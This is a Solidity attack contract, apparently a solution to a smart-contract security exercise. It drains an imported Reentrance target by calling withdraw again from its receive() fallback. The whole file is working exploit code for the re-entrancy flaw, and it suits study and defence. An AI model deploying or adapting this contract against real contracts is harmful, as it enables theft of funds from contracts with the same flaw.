//SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;
import "./Reentrance.sol";

contract AttackReentrance {
    Reentrance targetReentrance;
    uint256 immutable i_singleWithdrawAmount;

    constructor(
        address payable _targetContract,
        uint256 _singleWithdrawAmount
    ) public payable {
        targetReentrance = Reentrance(_targetContract);
        i_singleWithdrawAmount = _singleWithdrawAmount;
        targetReentrance.donate{value: msg.value}(address(this));
    }

    //Trigger a Re-entrancy attack through the withdraw function
    function attack() public {
        targetReentrance.withdraw(i_singleWithdrawAmount);
    }

    //Re-entrancy attack
    receive() external payable {
        targetReentrance.withdraw(i_singleWithdrawAmount);
    }
}
